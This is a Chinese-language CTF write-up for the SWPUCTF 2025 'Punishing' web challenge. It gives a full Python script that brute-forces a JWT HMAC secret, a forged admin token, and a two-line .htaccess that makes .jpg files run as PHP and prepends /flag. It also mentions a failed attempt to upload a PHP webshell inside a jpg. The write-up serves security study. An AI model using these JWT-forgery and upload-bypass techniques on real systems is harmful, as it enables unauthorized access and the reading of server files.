---
title: "[SWPUCTF 2025 秋季新生赛] Punishing：爆破 JWT 密钥伪造 admin，再用 .htaccess 拿 flag"
date: 2026-12-10 14:31:00 +0800
categories: [CTF竞赛]
tags: [JWT, 密钥爆破, 文件上传, .htaccess, auto_prepend_file, SWPUCTF]
---

一道“提权 + 文件上传”两段式的 Web 题。首页给了一个 role=guest 的 JWT，/upload.php 只有 role=admin 才能访问，目标就是伪造签名。提示语“Selena***，我只能帮你到这了”把密钥范围缩到 Selena 加三个字符——已知一个有效 token 就能完全离线爆破，不需要发任何请求：把 h:p 取出来做 HMAC-SHA256，用字符串+数字三位穷举比对签名，最后跑出 key = Selenahyw，再签一个 role=admin 的 token 即可进上传页。上传这关同样有思路：白名单只放行 .jpg 和 .htaccess，内容全文件扫描拦 <?，所以“在 jpg 里埋短标签木马”必死；但 .htaccess 不受 <? 检查，且 /uploads/ 的 AllowOverride 含 Options + FileInfo、mod_php 存在，于是写入两行——AddType application/x-httpd-php .jpg 把 jpg 当 PHP 解析，php_value auto_prepend_file /flag 把 flag 作为 PHP 源码前置包含；flag 文件本身没有 <? 标签，内容会被原样输出。文中附完整的离线爆破脚本、伪造后的 token、两行 .htaccess 配置和逐步截图，从解 token 到最后拿 flag 全程可复现。
![image-20261127144716-z6t4qp9](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127144716-z6t4qp9.png)
根据题目的提示和目录扫描的结果来看
![image-20261127144829-emp9c5e](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127144829-emp9c5e.png)
因该是要提升权限来文件上传
```
 token=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6Ikx1Y2lhIiwicm9sZSI6Imd1ZXN0In0.9775pWUcQiz0tJJ04SZC-mKgBdLs7KygnOsdDEz3WcE
```
解出来是：
```
{"username":"Lucia","role":"guest"}
```
`/upload.php` 只有 `role=admin` 才能访问，否则 403。所以目标是伪造 `role=admin` 的签名。
首页有一句提示：
```
好心小梅：Selena***，我只能帮你到这了
```
意思是密钥大概是 `Selena` 加三个字符。由于已知一个有效 token，可以直接在本地跑 HMAC 比对，不需要发请求：
```
import hmac, hashlib, base64, itertools, string

token = "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VybmFtZSI6Ikx1Y2lhIiwicm9sZSI6Imd1ZXN0In0.9775pWUcQiz0tJJ04SZC-mKgBdLs7KygnOsdDEz3WcE"
h, p, sig = token.split(".")
msg = f"{h}.{p}".encode()

def b64url(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

for combo in itertools.product(string.ascii_letters + string.digits, repeat=3):
    key = ("Selena" + "".join(combo)).encode()
    if b64url(hmac.new(key, msg, hashlib.sha256).digest()) == sig:
        print("key =", key.decode())
        break
```
爆破出密钥
```
key = Selenahyw
```
获得新的签证然后带上这个进行访问/uplaod.php
![image-20261127150656-ipfpz6l](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127150656-ipfpz6l.png)
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6Ikx1Y2lhIiwicm9sZSI6ImFkbWluIn0.-1jyUSd9V9Kfa5KQV6eGnkART_ir0iusx0Vp-ZdrGjk
```
![image-20261127150432-qnewwrq](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127150432-qnewwrq.png)
![image-20261127150649-8n1ulcu](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127150649-8n1ulcu.png)
上传失败，上传jpg的文件里面是一个短标签的木马，
上传白名单只允许`.jpg` 和`.htaccess` ，内容过滤拦截`<?` （全文件扫描，深埋无效）。但`.htaccess` 内容不受`<?` 检查，且`/uploads/` 的`AllowOverride` 包含`Options` +`FileInfo` （mod_php 存在）：
```
AddType application/x-httpd-php .jpg
php_value auto_prepend_file /flag
```
访问已存在的良性地`/uploads/t.jpg` ：mod_php 因 AddType 把 .jpg 当 PHP 执行 → auto_prepend_file 把`/flag` 内容作为 PHP 源码前置包含。flag 文件无`<?` 标签 → 内容原样输出：
![image-20261127151504-l2yoj47](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127151504-l2yoj47.png)
![image-20261127152838-zo3gzys](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127152838-zo3gzys.png)
上传成功
然后上传一个随便的文件
![image-20261127152315-x785d78](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127152315-x785d78.png)
![image-20261127152929-cuvfivd](https://toxic1-sudo.github.io/assets/posts/swpuctf2025-punishing-jwt-htaccess/image-20261127152929-cuvfivd.png)
最后直接上传得到flag
